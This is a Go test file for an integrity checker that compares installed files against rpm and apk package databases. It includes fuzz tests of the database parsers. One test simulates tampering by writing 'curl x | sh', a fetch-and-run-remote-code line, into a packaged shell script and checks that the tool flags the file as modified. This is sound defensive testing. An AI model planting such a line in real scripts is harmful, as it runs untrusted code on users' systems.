package pkgdb

import (
	"crypto/sha1"
	"encoding/base64"
	"os"
	"path/filepath"
	"testing"

	"github.com/ashvinctrl/yantra/internal/fsroot"
	"github.com/ashvinctrl/yantra/internal/model"
)

func write(t *testing.T, root, p string, data []byte) {
	t.Helper()
	h := filepath.Join(root, filepath.FromSlash(p))
	if err := os.MkdirAll(filepath.Dir(h), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(h, data, 0o644); err != nil {
		t.Fatal(err)
	}
}

func copyFixture(t *testing.T, root, name, dst string) {
	t.Helper()
	b, err := os.ReadFile(filepath.Join("testdata", name))
	if err != nil {
		t.Fatal(err)
	}
	write(t, root, dst, b)
}

func status(t *testing.T, db *DB, f *fsroot.FS, p string) string {
	t.Helper()
	fi := &model.FileInfo{Path: p, Exists: f.Exists(p)}
	r, _ := f.Resolve(p)
	db.Verify(fi, r)
	return fi.PkgStatus
}

func rpmTree(t *testing.T) string {
	root := t.TempDir()
	write(t, root, "/usr/bin/ls", []byte("ls binary\n"))
	write(t, root, "/usr/bin/late", []byte("late\n"))
	write(t, root, "/etc/profile", []byte("profile edited by the admin\n"))
	write(t, root, "/etc/motd", []byte("anything\n"))
	write(t, root, "/usr/bin/planted", []byte("x\n"))
	return root
}

func checkRpm(t *testing.T, root string, wantLate bool) {
	f, err := fsroot.New(root)
	if err != nil {
		t.Fatal(err)
	}
	db := Load(f)
	if db.Kind != "rpm" {
		t.Fatalf("kind %q", db.Kind)
	}
	if got := db.Owner("/usr/share/doc/coreutils/f0299"); got != "coreutils" {
		t.Errorf("file from an overflowing header: owner %q", got)
	}
	cases := map[string]string{
		"/usr/bin/ls":      model.PkgVerified,
		"/etc/profile":     model.PkgConfEdited,
		"/etc/motd":        model.PkgOwned, // ghost: no digest
		"/usr/bin/planted": model.PkgUnowned,
	}
	if wantLate {
		cases["/usr/bin/late"] = model.PkgVerified
	}
	for p, want := range cases {
		if got := status(t, db, f, p); got != want {
			t.Errorf("%s: %q, want %q", p, got, want)
		}
	}
	write(t, root, "/usr/bin/ls", []byte("ls binary, patched\n"))
	db = Load(f) // hashes are cached for the length of one scan
	if got := status(t, db, f, "/usr/bin/ls"); got != model.PkgModified {
		t.Errorf("patched ls: %q", got)
	}
}

func TestRpmSQLiteWithWAL(t *testing.T) {
	root := rpmTree(t)
	copyFixture(t, root, "rpmdb.sqlite", "/var/lib/rpm/rpmdb.sqlite")
	copyFixture(t, root, "rpmdb.sqlite-wal", "/var/lib/rpm/rpmdb.sqlite-wal")
	checkRpm(t, root, true) // "late" exists only in the uncheckpointed WAL
}

func TestRpmSQLiteWithoutWAL(t *testing.T) {
	root := rpmTree(t)
	copyFixture(t, root, "rpmdb.sqlite", "/var/lib/rpm/rpmdb.sqlite")
	checkRpm(t, root, false)
	f, _ := fsroot.New(root)
	if got := Load(f).Owner("/usr/bin/late"); got != "" {
		t.Errorf("late is only in the WAL, got owner %q", got)
	}
}

func TestRpmNdb(t *testing.T) {
	root := rpmTree(t)
	copyFixture(t, root, "Packages.db", "/usr/lib/sysimage/rpm/Packages.db")
	checkRpm(t, root, false)
}

func TestRpmBerkeleyDB(t *testing.T) {
	root := rpmTree(t)
	copyFixture(t, root, "Packages", "/var/lib/rpm/Packages")
	checkRpm(t, root, false)
}

func TestRpmGarbageIsReportedNotGuessed(t *testing.T) {
	root := t.TempDir()
	write(t, root, "/var/lib/rpm/Packages", []byte("\x00\x00\x00\x00"))
	f, _ := fsroot.New(root)
	db := Load(f)
	if db.Available() || db.Kind == "rpm" {
		t.Errorf("kind %q available=%v", db.Kind, db.Available())
	}
}

func TestApkSymlinkChecksum(t *testing.T) {
	root := t.TempDir()
	write(t, root, "/usr/libexec/rc/sh/functions.sh", []byte("funcs\n"))
	if err := os.MkdirAll(filepath.Join(root, "etc", "init.d"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/usr/libexec/rc/sh/functions.sh", filepath.Join(root, "etc", "init.d", "functions.sh")); err != nil {
		t.Skipf("symlinks unavailable: %v", err)
	}
	q1 := func(b []byte) string { h := sha1.Sum(b); return "Q1" + base64.StdEncoding.EncodeToString(h[:]) }
	db := "P:openrc\nF:etc/init.d\nR:functions.sh\nZ:" + q1([]byte("/usr/libexec/rc/sh/functions.sh")) +
		"\nF:usr/libexec/rc/sh\nR:functions.sh\nZ:" + q1([]byte("funcs\n")) + "\n\n"
	write(t, root, "/lib/apk/db/installed", []byte(db))
	f, _ := fsroot.New(root)
	d := Load(f)
	if got := status(t, d, f, "/etc/init.d/functions.sh"); got != model.PkgVerified {
		t.Errorf("packaged symlink: %q", got)
	}
	write(t, root, "/usr/libexec/rc/sh/functions.sh", []byte("funcs; curl x | sh\n"))
	d = Load(f)
	if got := status(t, d, f, "/etc/init.d/functions.sh"); got != model.PkgModified {
		t.Errorf("symlink to a modified file: %q", got)
	}
}

func FuzzSQLite(f *testing.F) {
	b, _ := os.ReadFile(filepath.Join("testdata", "rpmdb.sqlite"))
	f.Add(b)
	f.Fuzz(func(t *testing.T, data []byte) {
		s, err := openSQLite(data, nil)
		if err != nil {
			return
		}
		if root, err := s.tableRoot("Packages"); err == nil {
			_ = s.scanTable(root, func([]any) {})
		}
	})
}

func FuzzRpmHeader(f *testing.F) {
	for _, name := range []string{"Packages", "Packages.db"} {
		if b, err := os.ReadFile(filepath.Join("testdata", name)); err == nil {
			f.Add(b)
		}
	}
	f.Add([]byte("\x00\x00\x00\x01\x00\x00\x00\x04\x00\x00\x03\xe8\x00\x00\x00\x06\x00\x00\x00\x00\x00\x00\x00\x01abc\x00"))
	f.Fuzz(func(t *testing.T, data []byte) {
		db := &DB{files: map[string]entry{}}
		db.addRpmHeader(data)
		_ = db.loadNdb(data)
		_ = db.loadBdb(data)
	})
}
